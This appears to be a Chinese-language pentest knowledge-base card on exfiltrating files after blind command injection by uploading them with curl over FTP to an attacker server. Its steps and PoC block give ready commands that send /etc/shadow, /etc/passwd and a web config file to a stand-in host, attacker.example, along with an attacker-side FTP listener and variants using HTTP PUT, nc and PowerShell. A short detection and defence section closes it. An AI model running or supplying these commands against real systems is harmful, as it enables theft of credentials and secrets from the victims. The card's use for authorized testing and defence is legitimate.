---
id: web-generic-command-injection-blind-exfil-curl-t-ftp-upload
title: 盲命令执行走 FTP 通道外带文件：curl -T <file> ftp://<host> --user <user>:<pass> 以 STOR 把整个文件上传到攻击者 FTP 服务器
type: scenario
domain: web
path: web/generic
technique: blind-command-exec-curl-t-ftp-upload-exfil
tags:
- command-injection
- blind
- exfiltration
- ftp
- curl
- oob
- file-exfil
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1432
  verified_at: '2026-12-20T17:00:23+08:00'
  notes: 已对照原文核对：curl -T {path to file} ftp://xxx -user {username}:{password} 传输到 FTP 的命令与原文一致（原文用全角/短横线排版，卡片统一为 ASCII 选项）；未实测
url: /docs/web/generic/web-generic-command-injection-blind-exfil-curl-t-ftp-upload/
draft: false
kb_aliases:
- curl -T ftp 外带
- curl FTP 上传外带
- STOR 外带文件
- 盲命令执行文件外带 FTP
- curl --user ftp 上传
---

## 一句话结论

盲命令执行拿不到回显时，若目标有支持 FTP 的 curl 且能出站到攻击者 FTP 服务器，可用 `curl -T <文件> ftp://<host> --user <user>:<pass>` 让 curl 走 FTP 的 STOR 把目标文件整份上传到攻击者 FTP 目录，攻击者直接取回文件；相比把内容塞进 HTTP 头或 URL，FTP 上传没有换行与长度限制，适合整份带出源码、配置和数据库转储。

## 原理

- **curl -T 遇到 ftp:// 走 FTP 上传**：`-T`（上传）配合 `ftp://` URL 时，curl 用 FTP 协议连接目标（默认 21 端口），`USER`/`PASS` 登录后发送 `STOR <远程文件名>`，把本地文件内容经数据通道整份上传；`--user user:pass` 提供登录凭据（也可内联在 URL 里 `ftp://user:pass@host/`）。
- **没有长度限制**：外带内容作为文件体走数据通道，不像 HTTP 头的值（不能有换行、有长度上限）或 URL 路径那样需要编码/分片，二进制文件也可原样带走。
- **为什么用 FTP 通道**：部分老网络/出口策略只放行 FTP 或对 HTTP 出站做了限制；只要目标出站能连攻击者 FTP 控制端口（21）及被动/主动数据端口，就能建一条完整的上传通道。原文把它列为命令执行后可出网时的外带方式之一：`curl –T {path to file} ftp://xxx.xxx.xxx.xxx –user {username}:{password}`。
- **限制**：FTP 是明文协议，凭据和文件内容可被链路中间设备看到；需要 curl 编译时带 FTP 支持（主流发行版默认 libcurl 支持）；防火墙需放行数据连接（被动模式下通常是高位端口段）；目标无 curl 或出站 21 被限时不可用。

## 触发条件

- 存在命令执行（通常为盲/半盲，需要把目标上的文件或命令输出带出）。
- 目标装有 curl 且支持 FTP 协议。
- 目标可出站访问攻击者的 FTP 服务器（21 端口与控制/数据连接）。
- 攻击者有一个可写 FTP 账号或匿名可写目录，能事后读取上传的文件。

## 利用步骤

1. 攻击者在 VPS 起 FTP 服务并建可写账号（vsftpd/pure-ftpd，或临时用 pyftpdlib 起一个带写权限的服务）。
2. 在命令执行点验证通道：`curl -T /etc/hostname ftp://attacker --user user:pass`，FTP 目录应出现 `hostname`。
3. 带出目标文件：`curl -T /var/www/html/config.php ftp://attacker/config.php --user user:pass`（或把命令输出先重定向成文件再 -T）。
4. 在攻击者 FTP 目录读取文件内容；需要多个文件就重复第 3 步。

## PoC

```bash
# 目标命令执行点（原文语法：-T 文件 ftp://主机 --user 用户:密码）
curl -T /var/www/html/config.php ftp://attacker.example --user user:pass

# 指定远程文件名（ftp URL 里的路径即 STOR 的文件名）
curl -T /etc/shadow ftp://attacker.example/shadow.txt --user user:pass

# 凭据内联写法等价
curl -T /etc/passwd ftp://user:pass@attacker.example:21/passwd.txt
```

```bash
# 攻击者侧（示意）：起一个可写 FTP 服务等待接收
python -m pyftpdlib -p 21 -w
```

说明：仅用于授权测试；FTP 明文传输，示例凭据/主机需替换为自己的测试环境。

## 变体与关联

- 变体：`-T` 也可对 HTTP 端点做 PUT 上传（`curl -T file http://attacker/upload/`）；`curl -F name=@file` 走 multipart POST；wget 没有 FTP 上传能力，只能 `--post-file`/`--post-data` 走 HTTP；无 curl 时可用 `nc` 推送或 PowerShell 的 WebClient/FTPWebRequest。
- 关联：[[web-generic-command-injection-blind-exfil-wget]]（wget 头/POST 外带）、[[web-php-rce-exec-silent-curl-oob-exfil]]（curl --data 外带命令输出）、[[web-generic-command-injection-filename-blind-sleep-ping-ngrok-curl-f-exfil]]（curl -F @file 上传外带）、[[web-generic-command-injection-blind-exfil-netcat]]（nc 推送文件）、[[web-generic-command-injection-blind-exfil-telnet]]。
- 边界：出站 21/被动端口被限、curl 无 FTP 支持、无 curl、FTP 服务端未开写权限时失效；拿命令输出（而非文件）带出时，先 `命令 > out.txt` 再 `-T out.txt`。

## 检测与防御

- 检测：进程命令行出现 `curl -T ... ftp://` / `--user`；Web 进程派生的 curl 子进程；出站到陌生地址 21 端口及 FTP `STOR` 命令（IDS/代理日志）；FTP 数据通道异常外联。
- 防御：出站白名单只放行必要端口/协议（默认阻断 FTP）；限制 Web 进程可执行子进程与命令；修复命令注入点；监控异常文件外传。
